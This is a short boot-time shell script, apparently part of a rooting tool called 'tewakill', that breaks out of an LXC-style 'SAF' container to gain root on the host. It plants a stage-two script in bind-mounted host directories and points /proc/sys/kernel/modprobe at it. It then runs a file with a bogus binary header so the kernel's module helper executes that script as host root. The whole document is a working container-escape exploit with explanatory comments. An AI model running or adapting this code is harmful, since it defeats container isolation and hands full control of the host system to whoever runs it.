#!/bin/sh
# SPDX-License-Identifier: AGPL-3.0-or-later
# Runs inside the SAF container as root at boot (called from /etc/rc.local).
#
# The container has its own mount/PID namespaces, so /proc/1/root is the
# container, not the host.  Escape with a global sysctl: /proc/sys/kernel/
# modprobe is 0644 and 4.1 does not namespace it, so euid 0 can point it at a
# host-visible helper.  request_module() then runs that helper from khelper,
# i.e. in the initial mount/PID namespaces, as host root.
DIR=/opt/tewakill
[ -x "$DIR/stage2.sh" ] || exit 1

try() {
    cdir=$1
    hpath=$2

    [ -d "$cdir" ] || return 1
    rm -f "$cdir/.tewakill-stage2.ok"
    cp "$DIR/stage2.sh" "$cdir/.tewakill-stage2" || return 1
    chmod 755 "$cdir/.tewakill-stage2" || return 1

    [ -w /proc/sys/kernel/modprobe ] || mount -o remount,rw /proc/sys 2>/dev/null
    echo "$hpath" > /proc/sys/kernel/modprobe 2>/dev/null || return 1

    # Unknown binary format -> search_binary_handler() -> request_module().
    printf '\336\255\276\357' > /tmp/.tewakill-trigger
    chmod 755 /tmp/.tewakill-trigger
    /tmp/.tewakill-trigger 2>/dev/null
    rm -f /tmp/.tewakill-trigger

    echo /sbin/modprobe > /proc/sys/kernel/modprobe 2>/dev/null

    # stage2 touches this from the host namespace; poll briefly because
    # request_module may complete asynchronously.
    i=0
    while [ $i -lt 10 ]; do
        [ -f "$cdir/.tewakill-stage2.ok" ] && return 0
        sleep 1
        i=$((i + 1))
    done
    return 1
}

# /e8cvar = host /var, /e8ctmp = host /tmp (lxc.mount.entry rw,rbind).
try /e8cvar/tmp /var/tmp/.tewakill-stage2 && exit 0
try /e8ctmp /tmp/.tewakill-stage2 && exit 0

# No direct /proc/1/root fallback here: that would execute su in the
# container's mount/PID namespace.  Only khelper (stage2) may start su.
exit 1
